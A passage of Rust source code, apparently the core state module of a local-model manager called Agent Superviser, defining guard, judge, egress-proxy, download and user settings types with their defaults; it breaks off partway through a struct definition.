//! The app's state and what it can do, independent of windows and menus.

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex, Weak};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use anyhow::{Context, bail};
use serde::{Deserialize, Serialize};
use superviser_core::awake::Awake;
use superviser_core::basalt::{self, BasaltRuntimeStatus, BasaltServer, BasaltServerConfig};
use superviser_core::catalog::{
    self, Catalog, CatalogModel, ContextTarget, Fit, FitOptions, KvCachePolicy, KvOffloadPolicy,
    KvType, ModelFormat, format_context,
};
use superviser_core::conversations::{self, Conversations};
use superviser_core::discover::{self, Discovery, Locations};
use superviser_core::entropy_runtime::{self, EntropyRuntimeStatus};
use superviser_core::hardware::{Hardware, ThermalMode, ThermalPacer, ThermalStatus};
use superviser_core::hub::{self, Hub};
use superviser_core::installed::{self, InstalledModel, Source};
use superviser_core::mlx::{self, MlxRuntimeStatus, MlxServer, MlxServerConfig};
use superviser_core::moeshift::{self, MoeshiftRuntimeStatus, MoeshiftServer, MoeshiftServerConfig};
use superviser_core::paths::{PROTECTED_NAMES, Paths};
use superviser_core::project::{Project, ProjectJudge};
use superviser_core::providers::SubscriptionProvider;
use superviser_core::runtime::{self, DEFAULT_SPEC_DRAFT_N_MAX, LazyEngram, LlamaRuntimeInfo, LlamaServer, ModelServer, ServerConfig, Speculative};
use superviser_core::sandbox::{self, Isolation, Network};
use superviser_core::splash::{self, SplashRuntimeStatus, SplashServer, SplashServerConfig};
use superviser_core::app_update::{
    self, AppReleaseInfo, AppUpdateState, AppUpdateStatus, StagedAppUpdate,
};
use superviser_core::updates::{self, RuntimeUpdateOutcome, RuntimeUpdateState};
use superviser_core::{opencode, secrets};
use superviser_guard::journal::Journal;
use superviser_guard::selfprotect::SelfProtection;
use superviser_guard::{
    CallEvent, EgressMode, EgressPolicy, EgressServer, GuardServer, Judge, JudgeOptions,
    ProjectRules, ProxyOptions, ProxyStatsSnapshot, UpstreamTarget, Verdict,
};

use crate::events::{AppEvent, DownloadEvent, EventBus};

pub const DEFAULT_GUARD_PORT: u16 = 8787;
/// The download id of the judge's model.
pub const JUDGE_DOWNLOAD: &str = "judge";
/// How downloads of the judge's model are named in the windows.
pub const JUDGE_NAME: &str = "the safety check model";

const MAX_EVENTS: usize = 200;
const LOAD_TIMEOUT: Duration = Duration::from_secs(600);
/// How long the Mac stays awake after a model call through the guard: long enough for an agent
/// in Terminal to run a command and call again.
const AWAKE_AFTER_CALL: Duration = Duration::from_secs(5 * 60);
/// How often the background supervisor checks child server health and idle-unload timers.
const SUPERVISOR_INTERVAL: Duration = Duration::from_secs(5);

/// Keeps the Mac awake for [`AWAKE_AFTER_CALL`] after it's dropped, coalesced onto a single
/// shared debounced timer instead of spawning a new 5-minute sleeping task per HTTP call.
struct AwakeAfter(Option<Awake>);

struct SharedAwakeDebounce {
    deadline: Instant,
    _hold: Option<Awake>,
    timer_running: bool,
}

static AWAKE_DEBOUNCE: std::sync::OnceLock<Mutex<SharedAwakeDebounce>> = std::sync::OnceLock::new();

impl Drop for AwakeAfter {
    fn drop(&mut self) {
        let Some(awake) = self.0.take() else { return };
        let Ok(handle) = tokio::runtime::Handle::try_current() else {
            return;
        };
        let state = AWAKE_DEBOUNCE.get_or_init(|| {
            Mutex::new(SharedAwakeDebounce {
                deadline: Instant::now(),
                _hold: None,
                timer_running: false,
            })
        });
        let should_spawn = {
            let mut guard = state.lock().unwrap_or_else(|e| e.into_inner());
            guard.deadline = Instant::now() + AWAKE_AFTER_CALL;
            if guard._hold.is_none() {
                guard._hold = Some(awake);
            }
            if guard.timer_running {
                false
            } else {
                guard.timer_running = true;
                true
            }
        };
        if should_spawn {
            handle.spawn(async move {
                loop {
                    let wait = {
                        let mut guard = state.lock().unwrap_or_else(|e| e.into_inner());
                        let now = Instant::now();
                        if guard.deadline <= now {
                            guard._hold = None;
                            guard.timer_running = false;
                            return;
                        }
                        guard.deadline.saturating_duration_since(now)
                    };
                    tokio::time::sleep(wait).await;
                }
            });
        }
    }
}

/// Ensures download tracking entries are always removed even if a download task panics or is aborted.
struct DownloadCleanupGuard {
    app: Arc<App>,
    id: String,
    active: bool,
}

impl DownloadCleanupGuard {
    fn new(app: Arc<App>, id: impl Into<String>) -> Self {
        Self { app, id: id.into(), active: true }
    }

    fn finish(mut self) {
        self.cleanup();
        self.active = false;
    }

    fn cleanup(&self) {
        self.app.downloads.lock().unwrap_or_else(|e| e.into_inner()).remove(&self.id);
        self.app.active_downloads.lock().unwrap_or_else(|e| e.into_inner()).remove(&self.id);
        self.app.resumable_downloads.lock().unwrap_or_else(|e| e.into_inner()).remove(&self.id);
        self.app.pausing_downloads.lock().unwrap_or_else(|e| e.into_inner()).remove(&self.id);
    }
}

impl Drop for DownloadCleanupGuard {
    fn drop(&mut self) {
        if self.active {
            self.cleanup();
        }
    }
}

/// Reads a JSON state file, backing up any corrupt file to `<path>.corrupt` and logging a warning
/// instead of silently discarding user data on the next write.
pub(crate) fn load_json_or_backup<T: Default + serde::de::DeserializeOwned>(
    path: &std::path::Path,
    label: &str,
) -> T {
    let bytes = match std::fs::read(path) {
        Ok(b) => b,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return T::default(),
        Err(e) => {
            tracing::warn!("failed to read {label} at {}: {e}", path.display());
            return T::default();
        }
    };
    match serde_json::from_slice::<T>(&bytes) {
        Ok(val) => val,
        Err(e) => {
            let mut backup = path.as_os_str().to_os_string();
            backup.push(".corrupt");
            let backup_path = std::path::PathBuf::from(backup);
            match std::fs::copy(path, &backup_path) {
                Ok(_) => tracing::warn!(
                    "corrupt {label} at {} ({e}); backed up to {} and fell back to defaults",
                    path.display(),
                    backup_path.display()
                ),
                Err(copy_err) => tracing::warn!(
                    "corrupt {label} at {} ({e}); failed to back up to {} ({copy_err}); fell back to defaults",
                    path.display(),
                    backup_path.display()
                ),
            }
            T::default()
        }
    }
}

/// Held for the duration of an in-flight guard request: keeps the Mac awake and tracks per-model
/// active call counts + last-activity timestamps so idle auto-unload never interrupts a request.
struct ActiveCallGuard {
    app: Weak<App>,
    model_id: Option<String>,
    _awake: AwakeAfter,
}

impl Drop for ActiveCallGuard {
    fn drop(&mut self) {
        if let Some(app) = self.app.upgrade()
            && let Some(id) = self.model_id.as_deref()
        {
            // Update `last_activity` BEFORE decrementing `active_calls` (in separate scopes matching
            // `check_health_and_idle`'s `last_activity` -> `active_calls` lock order) so a long
            // request can never briefly observe `active_calls == 0` alongside a stale timestamp.
            {
                app.last_activity
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .insert(id.to_string(), Instant::now());
            }
            {
                let mut active = app.active_calls.lock().unwrap_or_else(|e| e.into_inner());
                if let Some(count) = active.get_mut(id) {
                    *count = count.saturating_sub(1);
                    if *count == 0 {
                        active.remove(id);
                    }
                }
            }
        }
    }
}

/// Held from right after `thermal_pacer.wait_if_cooling()` finishes until the upstream response
/// completes, so cooldown sleep time is never fed back into `record_inference_duration()`.
struct ThermalInferenceGuard {
    app: Weak<App>,
    started_at: Instant,
}

impl Drop for ThermalInferenceGuard {
    fn drop(&mut self) {
        if let Some(app) = self.app.upgrade() {
            app.thermal_pacer
                .record_inference_duration(self.started_at.elapsed());
        }
    }
}

pub use superviser_core::model_families::{
    AcpReasoningConfig, CloudModelFamily, CloudModelSelection, CloudModelVersion, RawCloudModel,
    ReasoningLevel, ResolvedCloudModel, StalePinWarning, group_cloud_models,
    is_model_unavailable_error, recommended_default_reasoning, resolve_cloud_model,
    selection_from_legacy_raw_id,
};

/// Primary UI mode of Agent Superviser.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum AppMode {
    /// Integrated chat window, sandboxed projects, and local model management.
    #[default]
    Chat,
    /// Standalone guarded local model server for external harnesses or Chat UIs.
    Server,
}

impl AppMode {
    pub fn label(self) -> &'static str {
        match self {
            Self::Chat => "Chat",
            Self::Server => "Server",
        }
    }

    pub fn other(self) -> Self {
        match self {
            Self::Chat => Self::Server,
            Self::Server => Self::Chat,
        }
    }
}

/// Which model (if any) Server Mode should automatically load when Agent Superviser launches
/// (for example after a Mac restart or login).
/// Policy for automatically downscaling oversized images before sending them to vision models.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ImageResizePolicy {
    /// Downscale images exceeding `2048px` (or `.entropy/config.toml` `image_max_dimension` /
    /// `image_auto_resize` when configured).
    #[default]
    Auto,
    /// Downscale images exceeding `1024px` to save vision tokens on smaller local contexts.
    Compact1024,
    /// Disable automatic resizing and send full-resolution original images.
    Original,
}

impl ImageResizePolicy {
    pub const ALL: &'static [Self] = &[Self::Compact1024, Self::Auto, Self::Original];

    pub fn label(self) -> &'static str {
        match self {
            Self::Compact1024 => "Compact (1024px)",
            Self::Auto => "Auto (2048px)",
            Self::Original => "Original (off)",
        }
    }

    /// Resolves the effective max dimension against a loaded `EntropyConfig`.
    pub fn resolve(self, cfg: &entropy::EntropyConfig) -> Option<u32> {
        match self {
            Self::Auto => cfg.effective_image_max_dimension(),
            Self::Compact1024 => Some(1_024),
            Self::Original => None,
        }
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "policy", rename_all = "snake_case")]
pub enum StartupModelPolicy {
    /// Start the server immediately without loading any model; wait until an API request arrives.
    #[default]
    OnDemand,
    /// Automatically load whichever model was loaded most recently (`settings.last_model`).
    Previous,
    /// Automatically load a specific installed model by its installed ID.
    Specific { model_id: String },
}

fn default_download_connections() -> usize {
    superviser_core::hub_segments::DEFAULT_CONNECTIONS
}

/// The `download_connections` setting, read by [`App::hub`] (which has no `&self`).
static DOWNLOAD_CONNECTIONS: std::sync::atomic::AtomicUsize =
    std::sync::atomic::AtomicUsize::new(superviser_core::hub_segments::DEFAULT_CONNECTIONS);

fn default_true() -> bool {
    true
}

fn default_pr_max_fix_attempts() -> u32 {
    3
}

/// Per-model pre-load default run overrides (context cap, sampling temperature/top-p, default
/// reasoning level, and Dory 2.0 loop/KV overrides) editable in Settings → Models before loading
/// the model, and shareable as JSON.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct ModelRunConfig {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub context_target: Option<ContextTarget>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub temperature: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_p: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub reasoning: Option<ReasoningLevel>,
    /// Optional Dory 2.0 (`dory2`) recurrent loop count override (`1..=4`), passed as
    /// `--override-kv dory2.num_loops=int:K`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub dory2_num_loops: Option<u8>,
    /// When true on a Dory 2.0 (`dory2`) model, passes
    /// `--override-kv dory2.recurrent_kv_cache_mode=str:last_loop` to cut recurrent KV RAM usage.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub dory2_last_loop_kv: bool,
}

impl ModelRunConfig {
    pub fn is_empty(&self) -> bool {
        self.context_target.is_none()
            && self.temperature.is_none()
            && self.top_p.is_none()
            && self.reasoning.is_none()
            && self.dory2_num_loops.is_none()
            && !self.dory2_last_loop_kv
    }

    pub fn sanitized(mut self) -> Self {
        self.temperature = self
            .temperature
            .filter(|v| v.is_finite())
            .map(|v| (v.clamp(0.0, 2.0) * 100.0).round() / 100.0);
        self.top_p = self
            .top_p
            .filter(|v| v.is_finite() && *v > 0.0)
            .map(|v| (v.clamp(0.05, 1.0) * 100.0).round() / 100.0);
        self.dory2_num_loops = self.dory2_num_loops.map(|k| k.clamp(1, 4));
        self
    }

    /// Builds `llama-server --override-kv` entries for a Dory 2.0 (`dory2`) model.
    pub fn dory2_override_kv(&self) -> Vec<String> {
        let mut overrides = Vec::new();
        if let Some(loops) = self.dory2_num_loops {
            overrides.push(format!("dory2.num_loops=int:{}", loops.clamp(1, 4)));
        }
        if self.dory2_last_loop_kv {
            overrides.push("dory2.recurrent_kv_cache_mode=str:last_loop".to_string());
        }
        overrides
    }

    pub fn apply_to_sampling(&self, base: Option<catalog::Sampling>) -> Option<catalog::Sampling> {
        if self.temperature.is_none() && self.top_p.is_none() {
            return base;
        }
        let mut s = base.unwrap_or(catalog::Sampling {
            temperature: 0.7,
            top_p: 0.95,
            top_k: 0,
            min_p: 0.0,
            presence_penalty: 0.0,
            repeat_penalty: 1.0,
        });
        if let Some(t) = self.temperature {
            s.temperature = t;
        }
        if let Some(p) = self.top_p {
            s.top_p = p;
        }
        Some(s)
    }

    pub fn to_shareable_json(&self, model_id: &str) -> String {
        let mut obj = serde_json::json!({
            "schema": "agent-superviser/model-run-config/v1",
            "model_id": model_id,
            "context_target": self.context_target,
            "temperature": self.temperature,
            "top_p": self.top_p,
            "reasoning": self.reasoning,
        });
        if let Some(map) = obj.as_object_mut() {
            if let Some(loops) = self.dory2_num_loops {
                map.insert("dory2_num_loops".into(), serde_json::json!(loops));
            }
            if self.dory2_last_loop_kv {
                map.insert("dory2_last_loop_kv".into(), serde_json::json!(true));
            }
        }
        serde_json::to_string_pretty(&obj).unwrap_or_else(|_| "{}".to_string())
    }

    pub fn from_shareable_json(raw: &str) -> anyhow::Result<Self> {
        let parsed: Self = serde_json::from_str(raw.trim())
            .context("Invalid JSON preset (expected context_target, temperature, top_p, or reasoning)")?;
        Ok(parsed.sanitized())
    }
}

/// How a remembered window was shown.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WindowFrameState {
    #[default]
    Windowed,
    Maximized,
    Fullscreen,
}

/// A remembered window position and size in logical pixels (for maximized and fullscreen
/// windows, the size they return to).
#[derive(Debug, Clone, Copy, PartialEq, Serialize, Deserialize)]
pub struct WindowFrame {
    pub x: f32,
    pub y: f32,
    pub width: f32,
    pub height: f32,
    #[serde(default)]
    pub state: WindowFrameState,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Settings {
    /// UI mode: integrated Chat app or standalone guarded Server for external harnesses.
    #[serde(default)]
    pub mode: AppMode,
    /// Whether the user has explicitly chosen Chat or Server mode on first launch (or switched modes).
    #[serde(default)]
    pub mode_chosen: bool,
    /// Group chat threads by project in the sidebar (`true`) or show a unified chronological list (`false`).
    #[serde(default = "default_true")]
    pub sidebar_group_by_project: bool,
    /// Settings → Machines: discovery, pairing and the peer API (off by default).
    #[serde(default)]
    pub peers: crate::peers::PeerSettings,
    pub guard_port: u16,
    /// Block flagged calls (true) or only log them.
    pub block: bool,
    /// Run the catalog's decision model beside the chat model, ask it whether WARN calls
    /// serve the task, and block those that don't. Off by default: it takes memory.
    pub judge: bool,
    /// Block WARN calls when the judge gives no answer in time.
    pub judge_fail_closed: bool,
    /// Write OpenCode's config whenever a model starts.
    pub configure_opencode: bool,
    /// Offer models other apps already downloaded (LM Studio, Ollama, Hugging Face cache…).
    pub use_other_apps: bool,
    pub last_model: Option<String>,
    /// Projects, most recently opened first.
    pub projects: Vec<Project>,
    /// The first-run guide was finished or skipped.
    pub setup_done: bool,
    /// Save each model's last conversation to disk when it's unloaded, and load it back when
    /// the model starts again.
    pub save_conversations: bool,
    /// Optional idle timeout (in minutes) after which an unused model is automatically unloaded
    /// (saving its conversation first when `save_conversations` is enabled). `None` disables it
    /// once `idle_unload_configured` is true; on Macs with ≤ 24 GB RAM it defaults to 15 minutes
    /// until the user explicitly chooses another value or Off.
    #[serde(default)]
    pub idle_unload_minutes: Option<u32>,
    /// True once the user has explicitly selected an idle-unload setting (including Off).
    #[serde(default)]
    pub idle_unload_configured: bool,
    /// Show an OS desktop notification when an idle model is automatically unloaded so the user
    /// knows memory was freed and the model will reload automatically on the next request.
    #[serde(default = "default_true")]
    pub notify_idle_unload: bool,
    /// KV cache quantization policy (`auto` allows `K=q8_0 / V=q4_0` when needed to reach the
    /// target context; `always_q8` stays strictly at 8-bit).
    #[serde(default)]
    pub kv_cache_policy: KvCachePolicy,
    /// Where `llama-server` places the KV cache when GPU/VRAM is tight (`auto` offloads to host
    /// DDR RAM on discrete-GPU PCs when needed; `gpu_only` never offloads; `prefer_ram` always
    /// passes `--no-kv-offload` for GGUF models).
    #[serde(default)]
    pub kv_offload_policy: KvOffloadPolicy,
    /// Thermal / speed-limit mode (`full_speed`, `auto`, `quiet`, `cool`) for controlling heat
    /// and fan noise during long local inference runs.
    #[serde(default)]
    pub thermal_mode: ThermalMode,
    /// Target maximum context window (capped at each model's native `context_length`).
    #[serde(default)]
    pub context_target: ContextTarget,
    /// Whether the user explicitly chose a context cap (so existing settings files saved before
    /// the auto-max default migrate cleanly to `MaxNative`).
    #[serde(default)]
    pub context_target_configured: bool,
    /// Optional host RAM reserve (in whole GiB) kept free for the OS and other applications.
    /// `None` uses the system minimum reserve (e.g. macOS wired limit / OS floor).
    #[serde(default)]
    pub reserved_ram_gb: Option<u32>,
    /// Launch Agent Superviser automatically in the menu bar when macOS starts/logs in.
    #[serde(default)]
    pub launch_at_login: bool,
    /// Which model (if any) Server Mode should automatically load when the app starts.
    #[serde(default)]
    pub server_startup_model: StartupModelPolicy,
    /// Include local file paths alongside dragged & dropped images so the agent can inspect
    /// metadata or run local image tools on them inside the sandbox.
    #[serde(default = "default_true")]
    pub include_image_paths: bool,
    /// Policy for automatically downscaling oversized images (with EXIF orientation preserved)
    /// before sending them to local or ACP vision models.
    #[serde(default)]
    pub image_resize_policy: ImageResizePolicy,
    /// Remembered reasoning level per installed model id.
    #[serde(default)]
    pub model_reasoning: HashMap<String, ReasoningLevel>,
    /// Per-model pre-load default run overrides (context cap, temperature, top-p, reasoning).
    #[serde(default)]
    pub model_run_configs: HashMap<String, ModelRunConfig>,
    /// Preferred code editor app name (from `files::EDITORS`) for opening highlighted chat files.
    #[serde(default)]
    pub default_editor: Option<String>,
    /// Automatically check for and install weekly background updates to `llama.cpp` and the
    /// Apple Silicon MLX runtime without interrupting running models.
    #[serde(default = "default_true")]
    pub auto_update_runtimes: bool,
    /// Automatically check GitHub Releases daily for newer versions of Agent Superviser.
    #[serde(default = "default_true")]
    pub auto_check_app_updates: bool,
    /// Include pre-release (`-alpha`/`-beta`/`-rc`) versions when checking for Agent Superviser updates.
    #[serde(default)]
    pub app_update_include_prereleases: bool,
    /// External subscription harnesses enabled for Chat Mode (Antigravity, Claude, Codex, OpenCode Go).
    #[serde(default)]
    pub enabled_subscription_providers: Vec<SubscriptionProvider>,
    /// Whether the user has explicitly added or removed any external subscription harness.
    #[serde(default)]
    pub subscription_providers_configured: bool,
    /// Remembered selected model ID per external subscription harness (legacy raw ID fallback).
    #[serde(default)]
    pub subscription_models: HashMap<SubscriptionProvider, String>,
    /// Normalized model family & optional version pin per external subscription harness.
    #[serde(default)]
    pub subscription_model_selections: HashMap<SubscriptionProvider, CloudModelSelection>,
    /// Remembered reasoning level per cloud model family (`"{provider_id}:{family_id}"`).
    #[serde(default)]
    pub subscription_reasoning: HashMap<String, ReasoningLevel>,
    /// Model IDs explicitly hidden from the main Chat model picker per external subscription harness.
    #[serde(default)]
    pub hidden_subscription_models: HashMap<SubscriptionProvider, Vec<String>>,
    /// Default isolation, network, approvals, judge, and sandbox folder rules for newly created projects.
    #[serde(default)]
    pub project_defaults: superviser_core::project::ProjectDefaults,
    /// True once the user has explicitly saved `project_defaults` (otherwise newly created
    /// projects default to `Isolation::default_for_host()` — `LinuxVm` when available).
    #[serde(default)]
    pub project_defaults_configured: bool,
    /// Inject privacy/telemetry/auto-updater opt-out env flags (`CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1`,
    /// `DISABLE_TELEMETRY=1`, `DISABLE_AUTOUPDATER=1`, etc.) into external harnesses by default.
    #[serde(default = "default_true")]
    pub disable_harness_telemetry: bool,
    /// Route external harnesses through Agent Superviser's zero-MITM HTTP CONNECT egress proxy
    /// (blocking telemetry/analytics domains and logging blocked connections to Safety).
    #[serde(default = "default_true")]
    pub egress_proxy_enabled: bool,
    /// When `true` (default), the egress proxy enforces a strict domain allowlist (provider APIs,
    /// optional package registries, and project `allowed_hosts`). When `false`, blocks known
    /// telemetry/analytics domains and private/SSRF IPs while allowing other public hosts.
    #[serde(default = "default_true")]
    pub egress_strict_allowlist: bool,
    /// Include standard developer package registries (`github.com`, `crates.io`, `registry.npmjs.org`,
    /// `pypi.org`, etc.) in the strict egress allowlist.
    #[serde(default = "default_true")]
    pub egress_allow_package_registries: bool,
    /// Hash-check host external harness binaries (SHA-256) before launch and log a Safety alert
    /// if a binary changed unexpectedly since its previous run.
    #[serde(default = "default_true")]
    pub alert_on_harness_binary_drift: bool,
    /// Optional per-role default agent targets (`Code`, `Review`, `Plan`) for advanced users.
    #[serde(default)]
    pub agent_roles: crate::threads::AgentRolesConfig,
    /// Global master switch for MCP servers (`~/.config/entropy/config.toml` and trusted project
    /// `.entropy/config.toml`). Off by default for privacy, security, and lean context windows.
    #[serde(default)]
    pub mcp_enabled: bool,
    /// Optional global custom instructions appended to the built-in agent's system prompt.
    #[serde(default)]
    pub custom_system_prompt: String,
    /// Optional global quick-run shell commands shown in the Chat header `▶ Run` menu for every project.
    #[serde(default)]
    pub global_scripts: Vec<superviser_core::project::ProjectScript>,
    /// Automatically remove linked Git worktrees for threads that have been archived/settled for
    /// at least this many days (`Some(7)` by default; `None` disables automatic worktree cleanup).
    #[serde(default = "default_worktree_auto_cleanup_days")]
    pub worktree_auto_cleanup_days: Option<u32>,
    /// When `true` (default), automatic worktree cleanup skips worktrees that have uncommitted
    /// changes or unpushed commits so user work is never lost.
    #[serde(default = "default_true")]
    pub worktree_cleanup_skip_dirty: bool,
    /// Default target thread when a watched PR triggers an automatic fix (`current_thread` or `new_thread`).
    #[serde(default)]
    pub pr_watch_default_fix_target: crate::pr_watch::PrFixTarget,
    /// Default merge strategy used by PR watches (`squash`, `merge`, or `rebase`).
    #[serde(default)]
    pub pr_watch_default_merge_method: crate::git::PrMergeMethod,
    /// Default maximum automatic fix attempts per watched PR before pausing.
    #[serde(default = "default_pr_max_fix_attempts")]
    pub pr_watch_default_max_fix_attempts: u32,
    /// Which chat turn events raise a desktop notification (default: off).
    #[serde(default)]
    pub turn_notifications: crate::notify::TurnNotifications,
    /// What a subscription thread does when its turn hits a 5-hour or weekly usage limit
    /// (default: resume automatically once the limit resets).
    #[serde(default)]
    pub limit_reset_action: crate::usage_limit::LimitResetAction,
    /// Let agents read subscription usage windows (used %, reset time) through the read-only
    /// `usage_limits` thread tool. Off by default.
    #[serde(default)]
    pub agents_see_usage_limits: bool,
    /// Whether finished replies show the per-turn token stats footer (default: on).
    #[serde(default = "default_true")]
    pub show_turn_stats: bool,
    /// Connections a large model file downloads over (1 = a single stream).
    #[serde(default = "default_download_connections")]
    pub download_connections: usize,
    /// Opt-in OS desktop notifications for watched PR events (CI failures, passes, merges).
    /// Off by default.
    #[serde(default)]
    pub pr_system_notifications: bool,
    /// Send a PR system notification when Agent Superviser is not the focused window.
    #[serde(default = "default_true")]
    pub pr_notify_when_unfocused: bool,
    /// Send a PR system notification when viewing a different thread or project inside the app.
    #[serde(default = "default_true")]
    pub pr_notify_in_other_thread: bool,
    /// "Delete old tool-call output": a daily pass shrinks tool output in old and compacted
    /// stored chats (see `tool_output_retention`). Off by default.
    #[serde(default)]
    pub delete_old_tool_output: bool,
    /// Whether existing projects have had their kind inferred from their folder once. Projects
    /// were created as `Develop` before kinds were inferred, so a docs folder opened in Build mode.
    #[serde(default)]
    pub project_kinds_inferred: bool,
    /// Where the main window was and how big, restored on the next launch.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub main_window_frame: Option<WindowFrame>,
    /// Before projects: internet access for every folder, the folders opened, and how each
    /// was isolated. Read once to make projects of them, never written.
    #[serde(skip_serializing)]
    sandbox_network: Network,
    #[serde(skip_serializing)]
    recent_projects: Vec<String>,
    #[serde(skip_serializing)]
    project_isolation: HashMap<String, Isolation>,
}

impl Default for Settings {
    fn default() -> Self {
        Self {
            mode: AppMode::default(),
            mode_chosen: false,
            sidebar_group_by_project: true,
            peers: crate::peers::PeerSettings::default(),
            guard_port: DEFAULT_GUARD_PORT,
            block: true,
            judge: false,
            judge_fail_closed: false,
            configure_opencode: false,
            use_other_apps: true,
            last_model: None,
            projects: Vec::new(),
            setup_done: false,
            save_conversations: true,
            idle_unload_minutes: None,
            idle_unload_configured: false,
            notify_idle_unload: true,
            kv_cache_policy: KvCachePolicy::Auto,
            kv_offload_policy: KvOffloadPolicy::Auto,
            thermal_mode: ThermalMode::FullSpeed,
            context_target: ContextTarget::MaxNative,
            context_target_configured: false,
            reserved_ram_gb: None,
            launch_at_login: false,
            server_startup_model: StartupModelPolicy::OnDemand,
            include_image_paths: true,
            image_resize_policy: ImageResizePolicy::Auto,
            model_reasoning: HashMap::new(),
            model_run_configs: HashMap::new(),
            default_editor: None,
            auto_update_runtimes: true,
            auto_check_app_updates: true,
            app_update_include_prereleases: false,
            enabled_subscription_providers: Vec::new(),
            subscription_providers_configured: false,
            subscription_models: HashMap::new(),
            subscription_model_selections: HashMap::new(),
            subscription_reasoning: HashMap::new(),
            hidden_subscription_models: HashMap::new(),
            project_defaults: superviser_core::project::ProjectDefaults::default(),
            project_defaults_configured: false,
            disable_harness_telemetry: true,
            egress_proxy_enabled: true,
            egress_strict_allowlist: true,
            egress_allow_package_registries: true,
            alert_on_harness_binary_drift: true,
            agent_roles: crate::threads::AgentRolesConfig::default(),
            mcp_enabled: false,
            custom_system_prompt: String::new(),
            global_scripts: Vec::new(),
            worktree_auto_cleanup_days: default_worktree_auto_cleanup_days(),
            worktree_cleanup_skip_dirty: true,
            pr_watch_default_fix_target: crate::pr_watch::PrFixTarget::CurrentThread,
            pr_watch_default_merge_method: crate::git::PrMergeMethod::Squash,
            pr_watch_default_max_fix_attempts: 3,
            turn_notifications: crate::notify::TurnNotifications::default(),
            limit_reset_action: crate::usage_limit::LimitResetAction::default(),
            show_turn_stats: true,
            agents_see_usage_limits: false,
            download_connections: default_download_connections(),
            pr_system_notifications: false,
            pr_notify_when_unfocused: true,
            pr_notify_in_other_thread: true,
            delete_old_tool_output: false,
            project_kinds_inferred: false,
            main_window_frame: None,
            sandbox_network: Network::default(),
            recent_projects: Vec::new(),
            project_isolation: HashMap::new(),
        }
    }
}

impl Settings {
    /// Makes projects of the folders opened before there were projects.
    fn migrate(&mut self) {
        for path in std::mem::take(&mut self.recent_projects) {
            if self.projects.iter().any(|p| p.main().display().to_string() == path) {
                continue;
            }
            let mut project = Project::new(path.clone().into());
            project.network = self.sandbox_network;
            project.isolation = self.project_isolation.get(&path).copied().unwrap_or_default();
            self.projects.push(project);
        }
        self.project_isolation.clear();
        if !self.project_kinds_inferred {
            // Before kinds were inferred every opened folder became `Develop`, so a project still
            // marked `Develop` was not necessarily chosen as one. Settle those once; after this a
            // kind changed in Settings stays as chosen.
            for project in &mut self.projects {
                if project.kind == superviser_core::project::ProjectKind::Develop
                    && superviser_core::project::suggested_kind_for_folder(project.main())
                        == Some(superviser_core::project::ProjectKind::Office)
                {
                    project.kind = superviser_core::project::ProjectKind::Office;
                }
            }
            self.project_kinds_inferred = true;
        }
    }
}

#[derive(Debug, Clone, Serialize)]
#[serde(tag = "state", rename_all = "lowercase")]
pub enum ServerStatus {
    Stopped,
    Loading {
        model: String,
        name: String,
        #[serde(skip_serializing_if = "Option::is_none")]
        progress: Option<f32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        stage: Option<String>,
    },
    Running { model: String, name: String, context: u64 },
    Failed { model: String, error: String },
}

/// A model loaded (or loading, or failed to load), for Settings, the chat and the menu.
#[derive(Debug, Clone, Serialize)]
pub struct LoadedModel {
    pub id: String,
    pub name: String,
    pub alias: String,
    #[serde(default)]
    pub format: ModelFormat,
    #[serde(flatten)]
    pub state: LoadState,
    /// Of the memory a model may take (weights, context, buffers).
    pub memory: u64,
    /// Active speculative decoding mode once running (e.g. `"MTP + n-gram"`, `"n-gram"`).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub speculative: Option<String>,
    /// True when the KV cache is offloaded to host RAM (`llama-server --no-kv-offload`).
    #[serde(default)]
    pub kv_in_ram: bool,
    /// Host RAM bytes occupied by the KV cache when `kv_in_ram` is true.
    #[serde(default)]
    pub kv_ram_bytes: u64,
    /// Host RAM bytes occupied by offloaded MoE experts (hybrid VRAM + RAM offloading).
    #[serde(default)]
    pub ram_offload_bytes: u64,
    /// Number of concurrent inference slots configured for this server (`--parallel N`).
    pub parallel: u32,
    /// Of system memory, with the conversations it keeps.
    #[serde(skip)]
    ram: u64,
    /// Identifies the specific load attempt so an unload/reload race can't insert an old server.
    #[serde(skip)]
    load_id: u64,
}

#[derive(Debug, Clone, Serialize, PartialEq)]
#[serde(tag = "state", rename_all = "lowercase")]
pub enum LoadState {
    Loading {
        #[serde(skip_serializing_if = "Option::is_none")]
        progress: Option<f32>,
        #[serde(skip_serializing_if = "Option::is_none")]
        stage: Option<String>,
    },
    Running { context: u64 },
    Failed { error: String },
}

/// What loading a model takes: whether it fits now, else which loaded models to unload
/// (least recently used first) to make room.
#[derive(Debug, Clone, Serialize)]
pub struct Room {
    pub fits: bool,
    pub unload: Vec<String>,
}

struct Running {
    server: ModelServer,
    model: CatalogModel,
    /// What its conversation is saved with, if it may be (GGUF / llama-server only).
    key: Option<conversations::Key>,
    /// True when the active server can accept multimodal image inputs (`--mmproj` on GGUF, or
    /// a non-`mlx_lm` MLX backend).
